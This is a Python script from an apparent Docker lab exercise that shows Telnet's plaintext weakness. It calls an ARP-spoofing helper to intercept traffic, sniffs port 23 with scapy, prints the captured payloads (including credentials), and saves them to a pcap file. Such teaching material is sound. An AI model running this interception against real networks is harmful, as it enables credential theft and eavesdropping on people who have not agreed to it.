#!/usr/bin/env python3
"""
Phase 1 & 2: Telnet Traffic Sniffer
====================================
Sniffs TCP port 23 (Telnet) traffic on the Docker network.
Demonstrates that Telnet credentials and commands are visible in PLAIN TEXT.

Usage:
    python3 /scripts/sniff_telnet.py

Run this BEFORE starting the Telnet session from the client.
Press Ctrl+C to stop sniffing.
"""

from scapy.all import sniff, TCP, Raw, IP, wrpcap
import sys
import os
from datetime import datetime

sys.path.insert(0, '/scripts')
from mitm_helper import start_arp_spoofing

# Collected packets for pcap export
captured_packets = []

BANNER = """
╔══════════════════════════════════════════════════════╗
║       PHASE 1/2: TELNET TRAFFIC SNIFFER             ║
║       Capturing plaintext Telnet traffic...          ║
╚══════════════════════════════════════════════════════╝
"""

def process_packet(pkt):
    """Process each captured Telnet packet and display its contents."""
    captured_packets.append(pkt)

    if pkt.haslayer(Raw):
        payload = pkt[Raw].load
        src_ip = pkt[IP].src
        dst_ip = pkt[IP].dst
        src_port = pkt[TCP].sport
        dst_port = pkt[TCP].dport
        seq = pkt[TCP].seq
        ack = pkt[TCP].ack

        # Try to decode as ASCII text
        try:
            text = payload.decode('ascii', errors='replace')
        except:
            text = str(payload)

        # Clean up the text for display
        printable = ''.join(c if c.isprintable() or c in '\r\n\t' else '.' for c in text)

        if printable.strip():
            direction = "CLIENT → SERVER" if dst_port == 23 else "SERVER → CLIENT"
            print(f"\n{'─' * 60}")
            print(f"  [{direction}]")
            print(f"  {src_ip}:{src_port} → {dst_ip}:{dst_port}")
            print(f"  SEQ: {seq}  |  ACK: {ack}")
            print(f"  Payload ({len(payload)} bytes): {printable}")
            print(f"  Raw hex: {payload.hex()}")
            print(f"{'─' * 60}")


def main():
    print(BANNER)
    print(f"[*] Started at: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}")

    # Set up ARP spoofing to intercept client ↔ server traffic
    if not start_arp_spoofing():
        print("[!] ARP spoofing failed. Sniffing may not capture traffic.")

    print(f"[*] Sniffing Telnet traffic on port 23...")
    print(f"[*] Waiting for Telnet session from client...")
    print(f"[*] Press Ctrl+C to stop\n")

    try:
        # Sniff TCP port 23 traffic
        sniff(
            filter="tcp port 23",
            prn=process_packet,
            store=0
        )
    except KeyboardInterrupt:
        print(f"\n\n[*] Sniffing stopped.")
        print(f"[*] Total packets captured: {len(captured_packets)}")

        # Save captured packets to pcap file
        if captured_packets:
            pcap_file = "/tmp/telnet_capture.pcap"
            wrpcap(pcap_file, captured_packets)
            print(f"[*] Packets saved to {pcap_file}")

        print(f"\n[!] OBSERVATION: All Telnet data was visible in PLAIN TEXT!")
        print(f"[!] Credentials, commands, and output were all readable.")
        sys.exit(0)


if __name__ == "__main__":
    main()
